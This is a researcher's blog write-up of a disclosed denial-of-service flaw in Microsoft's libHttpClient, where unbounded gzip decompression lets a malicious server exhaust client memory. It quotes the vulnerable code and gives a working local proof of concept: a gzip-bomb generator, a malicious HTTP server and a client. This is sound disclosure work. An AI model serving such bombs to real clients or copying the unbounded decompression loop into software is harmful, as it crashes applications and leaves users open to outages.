---
title: "Uncontrolled Resource Consumption via Gzip Bomb Leads to DoS in Microsoft's libHttpClient"
date: '2026-12-09'
excerpt: 'Acknowledged in the MSRC Special Mentions for the first time.'
prog: 'RD'
org: 'Microsoft'
---


<div class="writeup-header">
<img src="/assets/logo/microsoft_logo.webp" alt="Microsoft logo" class="writeup-logo" />
<div class="writeup-header-text">
<div class="writeup-org">Microsoft</div>
<h1 class="writeup-title">Uncontrolled Resource Consumption via Gzip Bomb Leads to DoS in Microsoft's libHttpClient</h1>
<div class="writeup-date">December 2026 &mdash; Responsible Disclosure</div>
</div>
</div>

<p class="lead mb-4">Personally, this is one of the vulnerability research milestones I am proud of. One of my submitted reports was accepted despite being triaged as low severity with no bounty payout, and it led to my name being listed on the Microsoft Security Response Center (MSRC) Special Mentions page.</p>

<div class="text-center">
<a href="https://msrc.microsoft.com/special-mention" target="_blank" rel="noopener noreferrer" style="display:inline-block;">
<img src="./images/MSRC_specialmentions_hof_fullscreen.png" alt="MSRC Special Mentions" class="img-fluid rounded mb-4" style="max-width:720px; width:auto; display:block;" width="720" height="405" loading="lazy" decoding="async">
</a>
</div>

<p class="lead mb-4">Anyway, let me first explain the affected software and then move on to the vulnerability details. libHttpClient is a platform abstraction layer for HTTP and WebSocket. It is designed for use by the Microsoft Live Service API, PlayFab SDK, and game developers. The official open-source GitHub repository is here: <a href="https://github.com/microsoft/libHttpClient" target="_blank" rel="noopener noreferrer">https://github.com/microsoft/libHttpClient</a>.</p>


<p class="lead mb-4">The affected commit is <code>f7ba123977661c718b0de0613c18cbae19c2f2e8</code>. In this commit, <code>DecompressFromGzip</code> in <code>Source/HTTP/compression.cpp</code> decompresses a server-supplied gzip payload in a loop that keeps resizing a <code>std::vector</code> output buffer, with no upper bound on the total decompressed size. A malicious HTTP server can therefore respond with a gzip bomb, a tiny compressed payload that expands to many gigabytes, and the client process will exhaust all available virtual memory until the OS OOM killer terminates it.</p>

<p class="lead mb-4">Any application using libHttpClient that makes requests to untrusted or attacker-controlled servers is affected. The attacker only needs to serve a valid gzip-encoded response with <code>Content-Encoding: gzip</code>, and no authentication is required on the server side. The result is process termination, which is a denial of service (DoS) of the libHttpClient-based application.</p>

<p class="lead mb-4">The affected code in <code>Source/HTTP/compression.cpp</code> contains an unbounded decompression loop.</p>

```C++
static void DecompressFromGzip(
    http_internal_vector<uint8_t> const& inData,
    http_internal_vector<uint8_t>& outData)
{
    const int CHUNK = 16384;
    z_stream stream = {};
    inflateInit2(&stream, 16 + MAX_WBITS);

    stream.avail_in = static_cast<uInt>(inData.size());
    stream.next_in  = const_cast<Bytef*>(inData.data());

    int ret = Z_OK;
    do {
        outData.resize(outData.size() + CHUNK);  // ← grows unboundedly, no limit
        stream.avail_out = CHUNK;
        stream.next_out  = outData.data() + outData.size() - CHUNK;

        ret = inflate(&stream, Z_NO_FLUSH);
        if (ret == Z_OK) { continue; }
        else if (ret != Z_STREAM_END) {
            inflateEnd(&stream);
            outData.clear();
            return;
        }
        outData.resize(outData.size() - stream.avail_out);
    } while (ret != Z_STREAM_END);

    inflateEnd(&stream);
}
```

<p class="lead mb-4">The call site is in <code>Source/HTTP/httpcall.cpp</code>.</p>

```C++
// this triggers when response has Content-Encoding: gzip AND gzip magic bytes 0x1f 0x8b
if (responseBodyCompressed && responseIsGzip) {
    DecompressFromGzip(compressedBody, responseBody); // there is no size limit check
}
```

<p class="lead mb-4">Before I move on to the Proof of Concept (PoC), let me share the full environment setup I used. I used two WSL terminals instead of only one.</p>
<p class="lead mb-4">1. Open the first WSL terminal and install the required dependencies.</p>

```console
sudo apt-get update
sudo apt-get install -y git clang make autoconf automake libtool curl zip unzip tar zlib1g zlib1g-dev python3
```

<p class="lead mb-4">2. Next, we clone the GitHub repository. Note that we must check out the affected commit <code>f7ba123977661c718b0de0613c18cbae19c2f2e8</code>.</p>

```console
cd ~
git clone --recurse-submodules https://github.com/microsoft/libHttpClient.git
cd libHttpClient
git log -1 --format="%H %s"
```

<p class="lead mb-4">3. Build the Linux static library. The build has a strict dependency order. OpenSSL must be built first, then curl, then libHttpClient.</p>

```console
cd ~/libHttpClient/Build/libHttpClient.Linux
bash libHttpClient_Linux.bash -c Debug -st
```

<p class="lead mb-4">4. When done, verify that the libraries exist. We should see <code>libHttpClient.Linux.a</code>, <code>libcurl.a</code>, <code>libssl.a</code>, and <code>libcrypto.a</code> in their respective directories.</p>

```console
ls ~/libHttpClient/Out/x64/Debug/libHttpClient.Linux/
ls ~/libHttpClient/Out/x64/Debug/libcurl.Linux/
ls ~/libHttpClient/Out/x64/Debug/libssl.Linux/
ls ~/libHttpClient/Out/x64/Debug/libcrypto.Linux/
```

<p class="lead mb-4">Now for the PoC section.</p>
<p class="lead mb-4">1. First, we create a dedicated directory for the PoC.</p>

```console
mkdir -p /tmp/poc
```

<p class="lead mb-4">2. Save the Python script below as <code>/tmp/poc_bomb_gen.py</code> and run <code>python3 /tmp/poc_bomb_gen.py</code>.</p>

```Python
import gzip, io

TARGET_BYTES = 2 * 1024 * 1024 * 1024  # 2 GB uncompressed

buf = io.BytesIO()
with gzip.GzipFile(fileobj=buf, mode='wb', compresslevel=9) as gz:
    chunk = b'\x00' * (1 * 1024 * 1024)
    written = 0
    while written < TARGET_BYTES:
        to_write = min(len(chunk), TARGET_BYTES - written)
        gz.write(chunk[:to_write])
        written += to_write

data = buf.getvalue()
with open('/tmp/poc/bomb.gz', 'wb') as f:
    f.write(data)

print(f"Compressed size:   {len(data):,} bytes")
print(f"Uncompressed size: {TARGET_BYTES:,} bytes")
```

<p class="lead mb-4">3. Save the C++ script below as <code>/tmp/poc/poc_client.cpp</code>.</p>

```C++
#include <httpClient/httpClient.h>
#include <XAsync.h>
#include <XTaskQueue.h>
#include <cstdio>
#include <pthread.h>

static pthread_mutex_t g_mutex = PTHREAD_MUTEX_INITIALIZER;
static pthread_cond_t  g_cond  = PTHREAD_COND_INITIALIZER;
static bool            g_done  = false;

void CALLBACK OnComplete(XAsyncBlock* async)
{
    HCCallHandle call = reinterpret_cast<HCCallHandle>(async->context);

    HRESULT hr = XAsyncGetStatus(async, false);
    if (SUCCEEDED(hr)) {
        uint32_t status = 0;
        HCHttpCallResponseGetStatusCode(call, &status);
        size_t bodySize = 0;
        HCHttpCallResponseGetResponseBodyBytesSize(call, &bodySize);
        printf("[client] HTTP %u — decompressed body: %zu bytes\n", status, bodySize);
        printf("[client] NOTE: if you see this line, ulimit was not set or bomb was too small.\n");
    } else {
        printf("[client] Call ended with hr=0x%08X (expected if killed mid-decompress)\n", hr);
    }

    HCHttpCallCloseHandle(call);
    delete async;

    pthread_mutex_lock(&g_mutex);
    g_done = true;
    pthread_cond_signal(&g_cond);
    pthread_mutex_unlock(&g_mutex);
}

int main()
{
    printf("[client] Initializing libHttpClient...\n");
    HRESULT hr = HCInitialize(nullptr);
    if (FAILED(hr)) { printf("[client] HCInitialize failed: 0x%08X\n", hr); return 1; }

    // Create a task queue with ThreadPool dispatch so the HTTP work runs on background threads
    XTaskQueueHandle queue = nullptr;
    hr = XTaskQueueCreate(
        XTaskQueueDispatchMode::ThreadPool,
        XTaskQueueDispatchMode::ThreadPool,
        &queue);
    if (FAILED(hr)) { printf("[client] XTaskQueueCreate failed: 0x%08X\n", hr); return 1; }

    HCCallHandle call = nullptr;
    hr = HCHttpCallCreate(&call);
    if (FAILED(hr)) { printf("[client] HCHttpCallCreate failed: 0x%08X\n", hr); return 1; }

    HCHttpCallRequestSetUrl(call, "GET", "http://127.0.0.1:8888/bomb.gz");
    HCHttpCallRequestSetRetryAllowed(call, false);

    auto* async = new XAsyncBlock{};
    async->queue    = queue;
    async->context  = call;
    async->callback = OnComplete;

    printf("[client] Sending GET http://127.0.0.1:8888/bomb.gz\n");
    printf("[client] Server will send Content-Encoding: gzip\n");
    printf("[client] DecompressFromGzip() will now loop without bound...\n");
    printf("[client] Process will be killed by ulimit -v before laptop OOM\n");

    hr = HCHttpCallPerformAsync(call, async);
    if (FAILED(hr)) { printf("[client] HCHttpCallPerformAsync failed: 0x%08X\n", hr); return 1; }

    // Wait for completion callback (process will be killed before this returns)
    pthread_mutex_lock(&g_mutex);
    while (!g_done) {
        pthread_cond_wait(&g_cond, &g_mutex);
    }
    pthread_mutex_unlock(&g_mutex);

    XTaskQueueCloseHandle(queue);
    HCCleanup();
    return 0;
}
```

<p class="lead mb-4">4. We compile the PoC client.</p>

```console
LIBHC_ROOT=~/libHttpClient
LIB_OUT="${LIBHC_ROOT}/Out/x64/Debug/libHttpClient.Linux"

clang++ -std=c++17 -g \
    -I"${LIBHC_ROOT}/Include" \
    /tmp/poc/poc_client.cpp \
    "${LIB_OUT}/libHttpClient.Linux.a" \
    "${LIBHC_ROOT}/Out/x64/Debug/libcurl.Linux/libcurl.a" \
    "${LIBHC_ROOT}/Out/x64/Debug/libssl.Linux/libssl.a" \
    "${LIBHC_ROOT}/Out/x64/Debug/libcrypto.Linux/libcrypto.a" \
    -lpthread -ldl \
    -o /tmp/poc/poc_client
```

<p class="lead mb-4">5. Now we open a second WSL terminal and save the following script as <code>/tmp/poc/server.py</code>.</p>

```Python
import http.server, socketserver, os, sys

class BombHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        print(f"[server] {fmt % args}", flush=True)

    def do_GET(self):
        if self.path == '/bomb.gz':
            path = '/tmp/poc/bomb.gz'
            size = os.path.getsize(path)
            print(f"[server] Sending gzip bomb ({size:,} compressed bytes)", flush=True)
            self.send_response(200)
            self.send_header('Content-Encoding', 'gzip')
            self.send_header('Content-Type', 'application/octet-stream')
            self.send_header('Content-Length', str(size))
            self.end_headers()
            with open(path, 'rb') as f:
                self.wfile.write(f.read())
        else:
            self.send_response(404)
            self.end_headers()

print("[server] Listening on http://127.0.0.1:8888", flush=True)
with socketserver.TCPServer(("127.0.0.1", 8888), BombHandler) as httpd:
    httpd.serve_forever()
```

<p class="lead mb-4">6. Run the script using <code>python3 /tmp/poc/server.py</code> to start the server.</p>
<p class="lead mb-4">7. In the first WSL terminal from earlier, we will run the client.</p>

```console
ulimit -v 307200
echo "ulimit -v = $(ulimit -v) KB"
/tmp/poc/poc_client
```

<p class="lead mb-4">The expected PoC output in the first WSL terminal, which acts as the client, is as follows:</p>

```console
[client] Initializing libHttpClient...
[client] Sending GET http://127.0.0.1:8888/bomb.gz
[client] Server will send Content-Encoding: gzip
[client] DecompressFromGzip() will now loop without bound...
[client] Process will be killed by ulimit -v before laptop OOM
```

<p class="lead mb-4">I discovered and submitted this vulnerability on 30 October 2026. On 5 November 2026, MSRC replied as follows:</p>

![libHttpClient MSRC Reply](/images/libhttpclient_msrc_reply.png)

<p class="lead mb-4">I do not know the exact date my name was published on the MSRC Special Mentions page. I happened to browse it on 9 December 2026 and decided to write this blog post to close the case.</p>



<section class="text-center" style="margin-top:1.5rem; margin-bottom:1.5rem;">
<p class="mb-1" style="font-style:italic; font-size:1.125rem;">See you in the next hack.</p>
<p class="mb-0" style="font-weight:700;">@aaronamran</p>
<p class="text-muted small mt-1">December 2026</p>
</section>

<div class="writeup-nav">
</div>
</div>